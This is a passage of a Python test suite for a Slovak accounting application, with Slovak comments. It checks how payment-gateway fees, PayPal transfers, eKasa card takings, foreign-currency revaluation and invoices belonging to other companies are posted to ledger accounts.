    g = {x["key"]: x for x in d["groups"]["groups"]}; assert g["gwfee|568|1"]["sum"] == 15.8 and g["gateway|315.106|0"]["sum"] == 1284.2 and len(d["groups"]["singles"]) == 1 and "over" in d["entries"][4]["bank_why"]
    x = C.post(V + f"/documents/{d['id']}/post", json={"force": True}).json()                       # nepotvrdený riadok s nesúladom ide na 379.999
    assert sorted((e["md"], e["d"], e["amount"]) for e in x["entries"]) == [("221", "315.106", 98.8), ("221", "315.106", 1185.4), ("221", "379.999", 50), ("568", "315.106", 15.8)]
    assert [r["amount"] for r in x["meta"]["fee_rows"]] == [1.2, 14.6]
    assert next(i for i in C.get(V + "/reports/open-items").json() if i.get("gateway"))["balance"] == -1300


def test_paypal_is_a_gateway_or_an_own_account_and_the_program_asks_once():
    """PayPal: 315.110, kým firma z neho neplatí; keď z účtu odíde platba cez PayPal, program sa raz opýta. Pri vlastnom účte 221.x idú prevody cez 261 a otvorené návrhy sa prepíšu."""
    cid, V = _bank_firm("PayPal s. r. o."); C.post(V + "/bank-accounts", json={"iban": _uiban(29990001), "account": "221.1"})
    a = _load(V, [("2026-12-01", 300, "PayPal Europe S.a.r.l.", "withdrawal")]); assert a["entries"][0]["d"] == "315.110" and a["groups"]["paypal"] is None
    b = _load(V, [("2026-12-02", -45, "PayPal Europe S.a.r.l.", "PP.1234 SPOTIFY")], 2); assert b["entries"][0]["md"] == "378.999" and b["groups"]["paypal"] == "221.2"
    P = lambda **k: C.put(V + "/paypal", json=k)
    assert P(mode="x").status_code == 400 and P(mode="account", account="221.1").status_code == 400 and P(mode="account", account="315").status_code == 400
    r = P(mode="account").json(); assert r == {"paypal": "221.2", "rows": 1}
    assert C.get(V + f"/documents/{a['id']}").json()["entries"][0]["d"] == "261" and C.get(V + f"/documents/{b['id']}").json()["groups"]["paypal"] is None
    c = _load(V, [("2026-12-03", 100, "PayPal", "vyber"), ("2026-12-04", -60, "PayPal", "dobitie")], 3)
    assert [(e["md"], e["d"], e["bank_kind"]) for e in c["entries"]] == [("221", "261", "own"), ("261", "221", "own")]
    assert C.post(V + "/bank-accounts", json={"iban": _uiban(29990009), "account": "221.2"}).status_code == 400
    assert P(mode="gateway").json()["paypal"] == "315" and C.get(V + f"/documents/{a['id']}").json()["entries"][0]["d"] == "315.110"
    assert C.get(V + "/providers").json()["paypal"] == "315" and next(q for q in C.get(V + "/providers").json()["rows"] if q["key"] == "paypal")["used"]


def test_ekasa_card_takings_go_to_the_account_of_the_terminal():
    """Platby kartou z eKasa: jediný terminál firmy, inak 315.199; účtovník môže vybrať iný z tabuľky. Tým sa výplata z výpisu uzavrie."""
    cid, V = _bank_firm("Kasa terminál s. r. o.", vat_payer=1, ic_dph="SK2099999999", dic="2099999999")
    d = C.post(V + "/inbox?filename=report.xlsx", content=_ekasa_xlsx()).json(); assert d["terminal"]["account"] == "315.199"
    card = lambda **k: [(e["md"], e["d"], e["amount"]) for e in C.post(V + f"/documents/{d['id']}/ekasa-card", json={"": 100, **k}).json()["entries"] if e["md"].startswith("315")]
    assert card() == [("315.199", "211", 100)] and card(_account="315.104") == [("315.104", "211", 100)] and C.post(V + f"/documents/{d['id']}/ekasa-card", json={"": 100, "_account": "315"}).status_code == 400
    C.post(V + f"/documents/{d['id']}/post", json={"force": True}); _load(V, [("2026-12-30", 98, "SumUp", "payout")])
    assert C.get(V + "/providers").json()["terminal"] == "315.104"


def test_money_at_a_gateway_in_a_foreign_currency_is_revalued_as_one_balance():
    from app import fx
    cid, V = _bank_firm("Brána mena s. r. o.")
    for day, r in (("2026-12-01", 1.25), ("2026-12-31", 1.0)):
        C.post("/api/v1/fx/rates", json={"date": day, "currency": "USD", "rate": r})
    for ref in ("A1", "A2"):
        C.post(V + "/entries", json={"date": "2026-12-02", "md": "315.103", "d": "602", "currency": "USD", "fc_amount": 100, "ref": ref, "text": "Stripe"})
    pos = [q for q in fx.open_positions(cid, "2026-12-31") if q["account"] == "315.103"]
    assert len(pos) == 1 and (pos[0]["open_fc"], pos[0]["open_eur"], pos[0]["diff"]) == (200, 160, 40)
    assert C.post(V + "/fx/revalue", json={"date": "2026-12-31"}).status_code == 200
    assert next(i for i in C.get(V + "/reports/open-items").json() if i["account"] == "315.103")["balance"] == 200


def test_invoice_of_another_company_or_person_is_not_ours():
    """keď čítanie rozhodlo, že firma nie je ani dodávateľ, ani odberateľ, doklad to o sebe povie (tlačidlo Zaevidovať ako vystavenú sa neponúkne)."""
    from app import reader
    me = {"name": "Naša s. r. o.", "ico": "99000001", "dic": "2099000001", "ic_dph": None}
    us, a, b = {"name": "Naša s. r. o.", "ico": "99000001"}, {"name": "Iná a. s.", "ico": "99000002"}, {"name": "Ing. Vymyslená Osoba", "person": True}
    assert reader.not_ours(me, {"supplier": a, "customer": b}) and reader.not_ours(me, {"supplier": a, "customer": {"ico": "99000003"}})
    assert not reader.not_ours(me, {"supplier": us, "customer": a}) and not reader.not_ours(me, {"supplier": a, "customer": us})
    assert not reader.not_ours(me, {"supplier": a, "customer": {}}) and not reader.not_ours(me, {"supplier": {}, "customer": {}})       # nevie sa: ponuka ostáva
    assert not reader.not_ours(me, {"supplier": a, "customer": b, "party": {"role": "unknown"}})
